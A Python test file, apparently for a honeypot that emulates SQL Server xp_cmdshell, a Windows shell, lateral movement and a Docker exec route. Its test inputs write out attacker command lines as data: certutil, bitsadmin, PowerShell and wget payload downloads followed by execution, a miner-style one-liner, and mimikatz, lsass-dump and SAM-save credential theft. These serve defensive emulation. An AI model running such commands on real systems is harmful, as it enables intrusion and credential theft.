"""Stage 97: the steps that give a visitor command execution now lead somewhere.

The SQL Server decoy's xp_cmdshell lands on a pretend Windows database server, the pretend Windows shell runs
what a visitor downloaded, lets a planted password open a neighbour, and the Docker, Kubernetes, Jenkins and
portal routes answer from the pretend Linux shell. Nothing a visitor sends is run, fetched or contacted.
"""
from __future__ import annotations

import ast
import base64
import hashlib
import json
import struct
import time
import unittest
from pathlib import Path
from urllib.parse import quote

from uninvited import cloudpot, dbkit, mssqlpot, personas, portalpot, winshell
from uninvited import sqlcommon as sc

from tests.test_mssqlpot import batch, enter, payload, rows_text
from tests.test_winshell import RUN, parsed

ROOT = Path(__file__).resolve().parent.parent
WIN_PEER = "203.0.113.41"
DL = "ht" + "tp://203.0.113.7/m.exe"


def utf(text: str) -> bytes:
    return text.encode("utf-16-le")


def enable_cmdshell(s) -> None:
    s.feed(batch("exec sp_" + "configure 'show advanced options', 1; reconfigure"))
    s.feed(batch("exec sp_" + "configure 'xp_" + "cmdshell', 1; reconfigure"))


def xp(s, line: str) -> list[str]:
    return rows_text(s.feed(batch("exec xp_" + "cmdshell '" + line.replace("'", "''") + "'")))


class WinBase(unittest.TestCase):
    def setUp(self):
        winshell.SESSIONS.items.clear()
        sc._attempts.clear() if hasattr(sc, "_attempts") else None

    def sess(self, ident=None, key="t"):
        return winshell.SESSIONS.get(f"{key}:{WIN_PEER}", time.time(), ident)

    def run_in(self, sess, line):
        return winshell.shell(line, sess)


class SqlServerCommandShell(WinBase):
    def test_the_decoy_says_windows_everywhere(self):
        s = enter("sa", "sa")
        text = " ".join(rows_text(s.feed(batch("select @@version"))))
        self.assertIn("on Windows Server 2019", text)
        self.assertNotIn("Linux", mssqlpot.VERSION_TEXT)
        self.assertEqual(mssqlpot.SERVER_NAME, winshell.SQL_SERVER.host)
        self.assertEqual(s.record()["detail"]["service_account"], "NT Service\\MSSQLSERVER")

    def test_the_chain_from_sp_configure_to_a_download_that_runs(self):
        s = enter("sa", "sa")
        body = payload(s.feed(batch("exec xp_" + "cmdshell 'whoami'")))
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 15281)             # still blocked until it is turned on
        enable_cmdshell(s)
        rows = xp(s, "whoami & hostname & echo %USERNAME%")
        self.assertIn("output", rows[0])
        joined = "\n".join(rows)
        self.assertIn("nt service\\mssqlserver", joined)
        self.assertIn("SQL01", joined)
        self.assertIn("MSSQLSERVER", joined)
        rows = xp(s, "cd c:\\windows\\temp & cert" + "util -urlcache -split -f " + DL + " m.exe & m.exe -o pool & echo rc=%errorlevel% & tasklist | findstr m.exe")
        joined = "\n".join(rows)
        self.assertNotIn("is not recognized", joined)
        self.assertIn("rc=0", joined)
        self.assertIn("m.exe", joined.split("rc=0", 1)[1])                     # the started program is in tasklist
        rec = s.record()
        d = rec["detail"]
        json.dumps(d)
        self.assertEqual(rec["exploit"], "SQL Server Command Execution")
        step = d["shell"][1]
        self.assertEqual(set(step) - {"reuse_label"}, {"cmd", "out", "honey", "intents", "fetch", "persist"})
        self.assertIn("download", step["intents"])
        self.assertIn("execute", step["intents"])
        self.assertEqual(step["fetch"][0]["url"], "hxxp://203[.]0[.]113[.]7/m[.]exe")
        self.assertEqual(step["persist"][0]["kind"], "run")
        self.assertNotIn("http://", json.dumps(d["shell"]))

    def test_the_result_set_is_one_row_per_line_and_a_closing_null(self):
        s = enter("sa", "sa")
        enable_cmdshell(s)
        res = s.run_sql("exec xp_" + "cmdshell 'echo one & echo. & echo three'", mssqlpot._statements)[0]
        self.assertEqual(res.rows, [("one",), (None,), ("three",), (None,)])
        res = s.run_sql("exec xp_" + "cmdshell 'rem nothing'", mssqlpot._statements)[0]
        self.assertEqual(res.rows, [(None,)])

    def test_state_is_kept_for_the_address_across_connections(self):
        s = enter("sa", "sa")
        enable_cmdshell(s)
        xp(s, "echo marker-97 > c:\\windows\\temp\\note.txt")
        again = enter("sa", "sa")
        enable_cmdshell(again)
        self.assertIn("marker-97", "\n".join(xp(again, "type c:\\windows\\temp\\note.txt")))

    def test_the_database_machine_has_its_own_bait_and_the_same_disk_for_the_file_procedures(self):
        s = enter("sa", "sa")
        enable_cmdshell(s)
        joined = "\n".join(xp(s, "type c:\\sqljobs\\backup_orders.cmd"))
        self.assertIn(winshell.SQLJOB_PASSWORD, joined)
        self.assertNotIn("inetpub", "\n".join(xp(s, "dir c:\\")))
        tree = rows_text(s.feed(batch("exec xp_dirtree 'c:\\sqljobs', 1, 1")))
        self.assertIn("readme.txt", tree)
        self.assertTrue(s.record()["detail"]["honey_seen"])

    def test_a_planted_password_from_the_job_is_recorded_when_it_is_used(self):
        s = enter("sa", "sa")
        enable_cmdshell(s)
        joined = "\n".join(xp(s, "net use \\\\backup01\\winshare /user:backup01\\sqlbackup " + winshell.SQLJOB_PASSWORD + " & dir \\\\backup01\\winshare"))
        self.assertIn("Orders_full_20261217.bak", joined)
        rec = s.record()
        self.assertEqual(rec["honey"], "sql backup job password")
        self.assertNotIn(winshell.SQLJOB_PASSWORD, json.dumps(rec["detail"]["shell"]))
        self.assertIn("lateral", [p["kind"] for p in rec["detail"]["shell"][0]["persist"]])

    def test_ole_automation_runs_through_the_same_shell(self):
        s = enter("sa", "sa")
        enable_cmdshell(s)
        s.feed(batch("exec sp_" + "configure 'Ole Automation Procedures', 1; reconfigure"))
        out = payload(s.feed(batch("declare @s int; exec sp_" + "oacreate 'wscript.shell', @s output; "
                                   "exec sp_" + "oamethod @s, 'run', null, 'cmd /c whoami > c:\\windows\\temp\\w.txt'")))
        self.assertNotIn(b"\xaa", out[:1])
        rec = s.record()
        self.assertEqual(rec["detail"]["shell"][0]["cmd"], "cmd /c whoami > c:\\windows\\temp\\w.txt")
        self.assertIn("nt service\\mssqlserver", "\n".join(xp(s, "type c:\\windows\\temp\\w.txt")))

    def test_files_written_through_the_shell_are_artifacts_with_the_bytes_beside_the_detail(self):
        raw = b"MZ" + bytes(range(64)) + b"\x00\xff payload"
        b64 = base64.b64encode(raw).decode()
        s = enter("sa", "sa")
        enable_cmdshell(s)
        xp(s, f"echo {b64}> c:\\windows\\temp\\p.b64")
        joined = "\n".join(xp(s, "cert" + "util -decode c:\\windows\\temp\\p.b64 c:\\windows\\temp\\p.exe & c:\\windows\\temp\\p.exe"))
        self.assertIn(f"Output Length = {len(raw)}", joined)
        rec = s.record()
        json.dumps(rec["detail"])                                              # no bytes in what is written as JSON
        meta = {a["path"]: a for a in rec["detail"]["artifacts"]}
        exe = meta["c:\\windows\\temp\\p.exe"]
        self.assertEqual(exe["sha256"], hashlib.sha256(raw).hexdigest())
        self.assertEqual((exe["size"], exe["kind"], exe["how"]), (len(raw), "pe", "mssql xp_cmdshell file write"))
        self.assertNotIn("data", exe)
        full = {a["path"]: a for a in rec["artifacts"]}
        self.assertEqual(full["c:\\windows\\temp\\p.exe"]["data"], raw)
        self.assertEqual(set(full["c:\\windows\\temp\\p.exe"]), {"path", "sha256", "size", "kind", "arch", "data", "how"})
        self.assertEqual(len(s.record()["artifacts"]), len(rec["artifacts"]))  # asking twice does not double them

    def test_an_ordinary_login_and_the_command_cap(self):
        user, pw, _ = sc.Data(service="mssql").credential()
        low = enter(user, pw, db="billing")
        body = payload(low.feed(batch("exec xp_" + "cmdshell 'dir'")))
        self.assertEqual(struct.unpack("<I", body[3:7])[0], 229)
        self.assertNotIn("shell", low.record()["detail"])
        s = enter("sa", "sa")
        enable_cmdshell(s)
        for _ in range(sc.MAX_SHELL_RUNS + 5):
            mssqlpot.run_command(s.ctx, "echo x")
        self.assertEqual(len(s.ctx.shell), sc.MAX_SHELL_RUNS)
        self.assertLessEqual(len(s.record()["detail"]["shell"]), sc.MAX_SHELL_STEPS)


class WindowsIdentity(WinBase):
    def test_the_iis_machine_is_the_default_and_answers_as_before(self):
        s = self.sess()
        self.assertIsNone(s.ident)
        self.assertEqual(self.run_in(s, "whoami")["out"], "iis apppool\\defaultapppool\r\n")
        self.assertEqual(self.run_in(s, "cd")["out"], winshell.START_CWD.upper() + "\r\n")
        self.assertIn("w3wp.exe", self.run_in(s, "tasklist")["out"])
        self.assertIn("10.20.4.17", self.run_in(s, "ipconfig")["out"])
        self.assertIn(winshell.DB_PASSWORD, self.run_in(s, "type c:\\inetpub\\wwwroot\\web.config")["out"])
        self.assertIn("IIS APPPOOL\\DefaultAppPool", self.run_in(s, "whoami /groups")["out"])
        self.assertIn("0.0.0.0:80 ", self.run_in(s, "netstat -ano")["out"])
        self.assertIs(winshell.IIS.files, winshell.FILES)
        self.assertEqual((winshell.IIS.host, winshell.IIS.user, winshell.IIS.ip), (winshell.HOST, winshell.USER, winshell.IP))

    def test_two_machines_side_by_side_do_not_leak_into_each_other(self):
        web, db = self.sess(key="a"), self.sess(winshell.SQL_SERVER, key="b")
        self.assertEqual(self.run_in(db, "hostname")["out"], "SQL01\r\n")
        self.assertEqual(self.run_in(web, "hostname")["out"], "SRV-WEB04\r\n")
        self.assertIn("sqlservr.exe", self.run_in(db, "tasklist")["out"])
        self.assertNotIn("w3wp.exe", self.run_in(db, "tasklist")["out"])
        self.assertNotIn("sqlservr.exe", self.run_in(web, "tasklist")["out"])
        self.assertIn("cannot find", self.run_in(db, "type c:\\inetpub\\wwwroot\\web.config")["out"])
        self.assertIn("10.20.4.30", self.run_in(db, "ipconfig")["out"])
        self.assertIn("0.0.0.0:1433", self.run_in(db, "netstat -ano")["out"])
        self.assertEqual(self.run_in(db, "powershell -c \"$env:COMPUTERNAME; [Environment]::MachineName\"")["out"].split(), ["SQL01", "SQL01"])
        self.assertEqual(winshell._I(), winshell.IIS)                          # nothing is left set after a call

    def test_a_caller_can_bring_its_own_machine(self):
        mine = winshell.Identity(name="x", host="APP07", user="corp\\svc_app", domain="corp.local", ip="10.20.4.77", cwd="c:\\windows\\temp",
                                 sid="S-1-5-21-1-2-3-1105", account="CORP\\svc_app", env_user="svc_app", env_domain="CORP",
                                 profile="C:\\Users\\svc_app", admin=True, files={"c:\\windows\\temp\\a.txt": "hello\r\n"},
                                 dirs={"c:": (["Windows"], []), "c:\\windows": (["Temp"], []), "c:\\windows\\temp": ([], ["a.txt"])},
                                 processes=(("System", 4),))
        s = self.sess(mine)
        out = self.run_in(s, "hostname & whoami & echo %USERNAME%@%USERDOMAIN% & type a.txt")["out"]
        self.assertEqual(out, "APP07\r\ncorp\\svc_app\r\nsvc_app@CORP\r\nhello\r\n")

    def test_the_account_name_agrees_with_whoami_and_the_domain_with_the_neighbours(self):
        s = self.sess()
        self.assertEqual(self.run_in(s, "echo %USERDOMAIN%\\%USERNAME%")["out"].strip().lower(), self.run_in(s, "whoami")["out"].strip())
        self.assertEqual(self.run_in(s, "echo %COMPUTERNAME%")["out"], self.run_in(s, "hostname")["out"])
        self.assertIn("corp.local", self.run_in(s, "systeminfo | findstr /b Domain")["out"])
        self.assertIn("Member Server", self.run_in(s, "systeminfo")["out"])

    def test_the_iis_event_keeps_intents_fetch_and_persist(self):
        req = parsed(RUN, headers={"x-cmd": "cert" + "util -urlcache -f " + DL + " c:\\windows\\temp\\m.exe"})
        req.peer = WIN_PEER
        _reply, extra = personas.iis(req, {})
        row = extra["shell"][0]
        self.assertIn("download", row["intents"])
        self.assertEqual(row["fetch"][0]["tool"], "certutil")
        self.assertEqual(row["persist"], [])
        json.dumps(extra)


class RunningWhatWasDownloaded(WinBase):
    def setUp(self):
        super().setUp()
        self.s = self.sess()

    def out(self, line):
        return self.run_in(self.s, line)["out"]

    def test_a_download_has_one_plausible_size_everywhere(self):
        self.out("cd c:\\windows\\temp")
        for n, line in enumerate(("cert" + "util -urlcache -split -f " + DL + " a.exe", "bits" + "admin /transfer j " + DL + " c:\\windows\\temp\\b.exe",
                                  "cu" + "rl -o c.exe " + DL, "powershell -c \"Invoke-Web" + "Request " + DL + " -OutFile d.exe\"",
                                  "powershell -c \"(New-Object Net.WebClient).Download" + "File('" + DL + "','c:\\windows\\temp\\e.exe')\"")):
            self.out(line)
            name = "abcde"[n] + ".exe"
            size = self.s.fetched[-1]["size"]
            self.assertGreater(size, 20000)
            self.assertIn(f"{size:,} {name}", self.out("dir " + name))
            self.assertEqual(self.out(f"for %f in ({name}) do @echo %~zf").strip(), str(size))
            self.assertEqual(self.out(f"powershell -c \"(Get-Item {name}).Length\"").strip(), str(size))
        self.out("copy a.exe z.exe")
        self.assertIn(f"{self.s.fetched[0]['size']:,} z.exe", self.out("dir z.exe"))
        self.out("echo mine> a.exe")                                           # written over: the size is the text's again
        self.assertIn("6 a.exe", self.out("dir a.exe"))

    def test_every_way_of_starting_it_works_and_is_recorded(self):
        self.out("cd c:\\windows\\temp & cert" + "util -urlcache -f " + DL + " a.exe & cert" + "util -urlcache -f ht" + "tp://203.0.113.7/x.dll x.dll"
                 " & cert" + "util -urlcache -f ht" + "tp://203.0.113.7/s.vbs s.vbs")
        for line in ("a.exe", "c:\\windows\\temp\\a.exe --donate-level 1", ".\\a", "start a.exe", "start /b \"\" c:\\windows\\temp\\a.exe -B",
                     "rundll32 x.dll,Entry", "regsvr32 /s x.dll", "cscript //nologo s.vbs", "wscript s.vbs",
                     "powershell -c \"Start-Process c:\\windows\\temp\\a.exe -ArgumentList '-B'\"", "powershell -c \"& c:\\windows\\temp\\a.exe\"",
                     "wmic process call create \"c:\\windows\\temp\\a.exe\""):
            step = self.run_in(self.s, line)
            self.assertNotIn("is not recognized", step["out"], line)
            self.assertNotIn("cannot find", step["out"].lower(), line)
            self.assertEqual(self.out("echo %errorlevel%").strip(), "0", line)
            self.assertIn("execute", step["intents"], line)
            self.assertEqual(step["persist"][-1]["kind"], "run", line)
        self.assertIn("is not recognized", self.out("nosuch.exe"))
        self.assertIn("Can not find script file", self.out("cscript nosuch.vbs"))
        listing = self.out("tasklist")
        for image in ("a.exe", "rundll32.exe", "regsvr32.exe", "cscript.exe", "wscript.exe"):
            self.assertIn(image, listing)
        self.assertIn("a.exe", self.out("wmic process get name"))
        self.assertIn(" a", self.out("powershell -c \"Get-Process a\"").replace("\r\n", " "))

    def test_the_process_is_there_until_it_is_ended(self):
        self.out("cd c:\\windows\\temp & cert" + "util -urlcache -f " + DL + " a.exe & a.exe & a.exe")
        self.assertEqual(self.out("tasklist").count("a.exe"), 2)
        self.assertEqual(self.out("taskkill /f /im a.exe").count("SUCCESS"), 2)
        self.assertNotIn("a.exe", self.out("tasklist"))
        self.assertIn("not found", self.out("taskkill /f /im a.exe"))
        self.out("a.exe")
        pid = next(p for n, p in self.s.procs if n == "a.exe")
        self.assertIn("SUCCESS", self.out(f"taskkill /pid {pid} /f"))
        self.out("a.exe")
        self.assertIn("Cannot find a process", self.out("powershell -c \"Stop-Process -Name a -Force; Get-Process a\""))
        self.assertNotIn("a.exe", self.out("tasklist"))
        self.assertIn("Access is denied", self.out("taskkill /f /im lsass.exe"))
        for _ in range(winshell.MAX_PROCS + 10):
            self.out("a.exe")
        self.assertLessEqual(len(self.s.procs), winshell.MAX_PROCS)

    def test_a_batch_file_the_visitor_wrote_is_read_by_the_same_shell(self):
        self.out("cd c:\\windows\\temp & echo @echo off> r.bat & echo whoami>> r.bat & echo hostname>> r.bat")
        self.assertEqual(self.out("r.bat"), "iis apppool\\defaultapppool\r\nSRV-WEB04\r\n")
        self.assertEqual(self.out("call r"), "iis apppool\\defaultapppool\r\nSRV-WEB04\r\n")
        self.out("echo r.bat> loop.bat & echo loop.bat>> r.bat")              # a file that starts itself ends at the work cap
        self.assertLess(len(self.out("loop.bat")), winshell.MAX_OUTPUT + 1)

    def test_cmd_details_that_were_wrong(self):
        self.out("cd c:\\windows\\temp")
        self.assertEqual(self.out("echo one two three | findstr two | findstr one | findstr nine"), "")
        self.assertEqual(self.out("echo one two three | findstr two | findstr one | findstr three").strip(), "one two three")
        self.out("echo alpha> old.txt & ren old.txt new.txt")
        self.assertIn("cannot find", self.out("type old.txt"))
        self.assertEqual(self.out("type new.txt"), "alpha\r\n")
        self.assertIn("duplicate file name", self.out("echo x> other.txt & ren other.txt new.txt"))
        self.out("echo name=web04;role=iis> kv.txt & echo name=sql01;role=db>> kv.txt")
        self.assertEqual(self.out("for /f \"tokens=2,4 delims==;\" %a in (kv.txt) do @echo %a:%b"), "web04:iis\r\nsql01:db\r\n")
        self.assertEqual(self.out("for /f \"tokens=1* delims==\" %a in (kv.txt) do @echo %b"), "web04;role=iis\r\nsql01;role=db\r\n")
        self.assertEqual(self.out("for /f \"skip=1 tokens=2 delims==;\" %a in (kv.txt) do @echo %a"), "sql01\r\n")
        self.assertEqual(self.out("for /f %a in ('whoami') do @echo %a"), "iis\r\n")
        self.assertEqual(self.out("for /f \"tokens=*\" %a in ('whoami') do @echo %a"), "iis apppool\\defaultapppool\r\n")
        self.assertEqual(self.out("findstr sql01 < kv.txt"), "name=sql01;role=db\r\n")
        self.assertEqual(self.out("sort < kv.txt | findstr web04"), "name=web04;role=iis\r\n")
        self.assertIn("cannot find", self.out("findstr x < nosuch.txt"))
        self.out("set /p FIRST=<kv.txt")
        self.assertEqual(self.out("echo %FIRST%"), "name=web04;role=iis\r\n")
        self.out("echo a b | findstr a > piped.txt")
        self.assertEqual(self.out("type piped.txt").strip(), "a b")


class Neighbours(WinBase):
    def setUp(self):
        super().setUp()
        self.s = self.sess()

    def test_net_use_with_the_planted_password_and_with_a_wrong_one(self):
        share = "\\\\backup01\\iislogs"
        self.assertEqual(self.run_in(self.s, f"dir {share}")["out"], "Access is denied.\r\n")
        bad = self.run_in(self.s, f"net use {share} /user:backup01\\iislogs_rw Summer2026!")
        self.assertIn("System error 1326", bad["out"])
        self.assertEqual(bad["persist"][0]["kind"], "lateral")
        self.assertIn("refused", bad["persist"][0]["what"])
        self.assertNotIn("Summer2026!", json.dumps(bad["persist"]))
        self.assertFalse(bad["reuse"])
        self.assertEqual(self.run_in(self.s, "echo %errorlevel%")["out"].strip(), "1")
        self.assertEqual(self.run_in(self.s, f"type {share}\\restore-notes.txt")["out"], "Access is denied.\r\n")
        good = self.run_in(self.s, f"net use {share} /user:backup01\\iislogs_rw {winshell.SHIP_PASSWORD}")
        self.assertIn("completed successfully", good["out"])
        self.assertTrue(good["reuse"])
        self.assertEqual(good["reuse_label"], "log shipping script password")
        self.assertIn("lateral-movement", good["intents"])
        self.assertEqual(good["persist"][0], {"kind": "lateral", "what": f"net use {share} as backup01\\iislogs_rw: connected"})
        listing = self.run_in(self.s, f"dir {share}")["out"]
        self.assertIn("u_ex261217.log", listing)
        self.assertIn("4 File(s)", listing)
        self.assertEqual(self.run_in(self.s, f"dir /b {share}\\*.txt")["out"], "restore-notes.txt\r\n")
        self.assertIn("winshare", self.run_in(self.s, f"type {share}\\restore-notes.txt")["out"])
        self.assertIn("cannot find", self.run_in(self.s, f"type {share}\\nosuch.txt")["out"])
        self.assertIn(share, self.run_in(self.s, "net use")["out"])
        self.run_in(self.s, f"copy {share}\\restore-notes.txt c:\\windows\\temp\\n.txt")
        self.assertIn("winshare", self.run_in(self.s, "type c:\\windows\\temp\\n.txt")["out"])
        self.assertIn("deleted successfully", self.run_in(self.s, f"net use {share} /delete")["out"])
        self.assertEqual(self.run_in(self.s, f"dir {share}")["out"], "Access is denied.\r\n")

    def test_a_drive_letter_other_hosts_and_the_script_that_holds_the_password(self):
        self.assertIn("System error 53", self.run_in(self.s, "net use \\\\nosuchhost\\c$ /user:a b")["out"])
        self.assertIn("System error 67", self.run_in(self.s, f"net use \\\\backup01\\nosuch /user:a {winshell.SHIP_PASSWORD}")["out"])
        self.assertIn("System error 1326", self.run_in(self.s, f"net use \\\\dc01\\c$ /user:administrator {winshell.SHIP_PASSWORD}")["out"])
        self.assertIn("completed successfully", self.run_in(self.s, f"net use \\\\dc01\\c$ /user:administrator {winshell.OPS_PASSWORD}")["out"])
        self.assertIn("System error 1223", self.run_in(self.s, "net use \\\\ws-ops01\\scans")["out"])
        self.run_in(self.s, f"net use z: \\\\backup01\\iislogs {winshell.SHIP_PASSWORD} /user:backup01\\iislogs_rw")
        self.assertIn("u_ex261215.log", self.run_in(self.s, "dir z:")["out"])
        for n in range(winshell.MAX_MOUNTS + 6):
            self.run_in(self.s, f"net use \\\\backup01\\winshare /user:u{n} {winshell.SHIP_PASSWORD}")
        self.assertLessEqual(len(self.s.mounts), winshell.MAX_MOUNTS)
        fresh = self.sess(key="other")
        out = self.run_in(fresh, "c:\\inetpub\\scripts\\shiplogs.cmd")          # the bait script itself, started
        self.assertIn("completed successfully", out["out"])
        self.assertEqual(out["persist"][0]["kind"], "run")

    def test_sqlcmd_with_the_connection_string_login(self):
        ok = self.run_in(self.s, f"sqlcmd -S sql01 -U svc_orders -P {winshell.DB_PASSWORD} -Q \"select @@version; select name from sys.databases\"")
        self.assertIn("Microsoft SQL Server 2019", ok["out"])
        self.assertIn("Orders", ok["out"])
        self.assertIn("(5 rows affected)", ok["out"])
        self.assertEqual(ok["reuse_label"], "database password")
        self.assertEqual(ok["persist"][0], {"kind": "lateral", "what": "sqlcmd to sql01 as svc_orders: connected"})
        self.assertIn("lateral-movement", ok["intents"])
        self.assertIn("svc_orders", self.run_in(self.s, f"osql -S 10.20.4.30 -U svc_orders -P {winshell.DB_PASSWORD} -Q \"select system_user\"")["out"])
        self.assertIn("Msg 229", self.run_in(self.s, f"sqlcmd -S sql01 -U svc_orders -P {winshell.DB_PASSWORD} -Q \"exec xp_" + "cmdshell 'whoami'\"")["out"])
        bad = self.run_in(self.s, "sqlcmd -S sql01 -U sa -P Password1 -Q \"select 1\"")
        self.assertIn("Login failed for user 'sa'", bad["out"])
        self.assertIn("refused", bad["persist"][0]["what"])
        self.assertIn("Login failed", self.run_in(self.s, "sqlcmd -S sql01 -E -Q \"select 1\"")["out"])
        self.assertIn("actively refused", self.run_in(self.s, "sqlcmd -S localhost -U sa -P x -Q \"select 1\"")["out"])
        db = self.sess(winshell.SQL_SERVER, key="db")
        self.assertIn("NT SERVICE\\MSSQLSERVER", self.run_in(db, "sqlcmd -E -Q \"select system_user\"")["out"])

    def test_going_after_passwords_is_answered_by_the_accounts_rights_and_tagged(self):
        for line, want in (("reg save hklm\\sam c:\\windows\\temp\\sam.save", "Access is denied"),
                           ("vssadmin list shadows", "correct permissions"),
                           ("rundll32 C:\\windows\\system32\\comsvcs.dll, MiniDump 644 c:\\windows\\temp\\l.dmp full", ""),
                           ("procdump.exe -accepteula -ma lsass.exe l.dmp", "is not recognized"),
                           ("mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit", "is not recognized")):
            step = self.run_in(self.s, line)
            self.assertIn("credential-dumping", step["intents"], line)
            self.assertIn(want, step["out"], line)
        self.assertIn("cannot find", self.run_in(self.s, "type c:\\windows\\temp\\l.dmp")["out"])
        self.run_in(self.s, "cd c:\\windows\\temp & cert" + "util -urlcache -f ht" + "tp://203.0.113.7/mimikatz.exe mimikatz.exe"
                            " & cert" + "util -urlcache -f ht" + "tp://203.0.113.7/procdump64.exe procdump64.exe")
        out = self.run_in(self.s, "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit")["out"]
        self.assertIn("mimikatz(commandline) # sekurlsa::logonpasswords", out)
        self.assertIn("c0000061", out)
        self.assertIn("Access is denied", self.run_in(self.s, "procdump64.exe -accepteula -ma lsass.exe l.dmp")["out"])
        boss = winshell.Identity(name="adm", host="APP07", user="app07\\administrator", domain="corp.local", ip="10.20.4.77", cwd="c:\\windows\\temp",
                                 sid="S-1-5-21-1-2-3-500", account="APP07\\Administrator", env_user="Administrator", env_domain="APP07",
                                 profile="C:\\Users\\Administrator", admin=True, dirs={"c:": (["Windows"], []), "c:\\windows": (["Temp"], []),
                                                                                    "c:\\windows\\temp": ([], [])})
        a = self.sess(boss, key="adm")
        self.assertIn("completed successfully", self.run_in(a, "reg save hklm\\sam sam.save")["out"])
        self.assertIn("65,536 sam.save", self.run_in(a, "dir sam.save")["out"])
        self.run_in(a, "rundll32 comsvcs.dll, MiniDump 644 c:\\windows\\temp\\l.dmp full")
        self.assertIn("l.dmp", self.run_in(a, "dir /b")["out"])
        self.assertIn("No items found", self.run_in(a, "vssadmin list shadows")["out"])


class SharedHelpers(unittest.TestCase):
    def test_artifact_dict_shape_and_kinds(self):
        elf = b"\x7fELF\x02\x01\x01" + b"\0" * 9 + b"\x03\x00\x3e\x00" + b"\0" * 40
        a = dbkit.artifact("/tmp/x", elf, "test")
        self.assertEqual(list(a), ["path", "sha256", "size", "kind", "arch", "data", "how"])
        self.assertEqual((a["sha256"], a["size"], a["kind"], a["arch"], a["data"]), (hashlib.sha256(elf).hexdigest(), len(elf), "elf", "x86_64", elf))
        self.assertEqual(dbkit.artifact("a", b"#!/bin/sh\ncu" + b"rl x | sh\n", "t")["kind"], "script")
        self.assertEqual(dbkit.artifact("a", "plain words\n", "t")["kind"], "text")
        self.assertEqual(dbkit.artifact("a", bytes(range(256)), "t")["kind"], "data")
        big = dbkit.artifact("a", b"A" * (dbkit.MAX_ARTIFACT + 100), "t")
        self.assertEqual((big["size"], len(big["data"])), (dbkit.MAX_ARTIFACT + 100, dbkit.MAX_ARTIFACT))
        self.assertEqual(big["sha256"], hashlib.sha256(b"A" * (dbkit.MAX_ARTIFACT + 100)).hexdigest())
        rec = dbkit.attach_artifacts({"detail": {}}, [a] * 20)
        self.assertEqual(len(rec["artifacts"]), dbkit.MAX_ARTIFACTS)
        self.assertNotIn("data", rec["detail"]["artifacts"][0])
        json.dumps(rec["detail"])

    def test_the_linux_helper_keeps_rooms_apart_and_speaks_as_the_container(self):
        dbkit.forget_shells()
        one = dbkit.run_shell("203.0.113.9", "root", "echo here > /tmp/f; hostname; id", scope="docker:aaa", host="0a1b2c3d4e5f", container=True)
        self.assertEqual(one["out"], "0a1b2c3d4e5f\nuid=0(root) gid=0(root) groups=0(root)\n")
        self.assertEqual(dbkit.run_shell("203.0.113.9", "root", "cat /tmp/f", scope="docker:aaa")["out"], "here\n")
        self.assertNotIn("here", dbkit.run_shell("203.0.113.9", "root", "cat /tmp/f", scope="docker:bbb")["out"])
        self.assertIn("systemd", dbkit.run_shell("203.0.113.9", "root", "systemctl status ssh", scope="docker:aaa", container=True)["out"])
        self.assertEqual(set(dbkit.shell_step(one)), {"cmd", "out", "honey", "intents", "fetch", "persist"})
        self.assertLessEqual(len(dbkit.run_shell("203.0.113.9", "root", "echo " + "A" * 5000)["out"]), dbkit.MAX_SHELL_OUT)


class NothingLeavesTheseModules(unittest.TestCase):
    OWNED = ("winshell", "mssqlpot", "sqlcommon", "pgpot", "mysqlpot", "cloudpot", "portalpot", "dbkit", "mongopot", "personas")
    BANNED = {"subprocess", "socket", "ssl", "urllib.request", "http.client", "requests", "httpx", "ftplib", "smtplib", "telnetlib",
              "ctypes", "multiprocessing", "asyncio", "aiohttp", "paramiko", "pty", "shlex"}

    def test_no_module_imports_a_way_to_run_or_reach_anything(self):
        for name in self.OWNED:
            tree = ast.parse((ROOT / "uninvited" / f"{name}.py").read_text(encoding="utf-8"))
            for node in ast.walk(tree):
                mods = []
                if isinstance(node, ast.Import):
                    mods = [a.name for a in node.names]
                elif isinstance(node, ast.ImportFrom):
                    mods = [node.module or ""] + [f"{node.module}.{a.name}" for a in node.names]
                for m in mods:
                    self.assertFalse(m in self.BANNED or m.split(".")[0] in self.BANNED, f"{name} imports {m}")
                if isinstance(node, ast.Call):
                    fn = node.func
                    called = fn.id if isinstance(fn, ast.Name) else ""
                    self.assertNotIn(called, {"eval", "exec", "__import__", "compile", "open"}, f"{name} calls {called}")
                    if isinstance(fn, ast.Attribute) and isinstance(fn.value, ast.Name) and fn.value.id == "os":
                        self.assertNotIn(fn.attr, {"system", "popen", "startfile", "spawnl", "spawnv", "execv", "execl"}, f"{name} calls os.{fn.attr}")


# ----------------------------------------------------------------------------- Docker, Kubernetes, Jenkins and the portals

ROOT = Path(__file__).resolve().parent.parent
PEER = "203.0.113.70"
OTHER = "198.51.100.70"
NOW = 1_800_000_000.0
DROP = "ht" + "tp://203.0.113.7/x.sh"
MINER_LINE = ("cd /tmp; wg" + "et " + DROP + " -O x.sh; chmod +x x.sh; ./x.sh; id; uname -a; "
              "cat /proc/cpuinfo | grep -c processor")
POD = "orders-api-6d8f7c9b5-kq2xv"


def call(surface, method, path, headers=None, body=b"", peer=PEER):
    return cloudpot.handle(surface, method, path, headers or {}, body, peer)


def jcall(surface, method, path, body=None, peer=PEER):
    raw = b"" if body is None else json.dumps(body).encode()
    status, head, out, rec = call(surface, method, path, None, raw, peer)
    try:
        doc = json.loads(out.decode()) if out else None
    except ValueError:
        doc = None
    return status, dict(head), doc, rec


def unstream(data: bytes) -> bytes:
    """The payload of Docker's multiplexed stream frames."""
    out, i = b"", 0
    while i + 8 <= len(data):
        n = int.from_bytes(data[i + 4:i + 8], "big")
        out += data[i + 8:i + 8 + n]
        i += 8 + n
    return out


def docker_exec(container, line, peer=PEER):
    _, _, doc, _ = jcall("docker", "POST", f"/containers/{container}/exec", {"Cmd": ["sh", "-c", line]}, peer)
    status, _, body, rec = call("docker", "POST", f"/exec/{doc['Id']}/start", None, b'{"Detach":false}', peer)
    return status, unstream(body).decode(), rec


class Fixed(unittest.TestCase):
    def setUp(self):
        self._clock = cloudpot.clock
        cloudpot.clock = lambda: NOW
        cloudpot.reset()
        dbkit.forget_shells()
        portalpot.reset() if hasattr(portalpot, "reset") else None

    def tearDown(self):
        cloudpot.clock = self._clock
        cloudpot.reset()
        dbkit.forget_shells()


class DockerShell(Fixed):
    def test_exec_runs_a_miner_style_line_in_the_pretend_shell(self):
        status, text, rec = docker_exec("orders-api", MINER_LINE)
        host = cloudpot._docker_baked_id("orders-api")[:12]
        self.assertEqual(status, 200)
        self.assertIn("uid=0(root) gid=0(root) groups=0(root)", text)
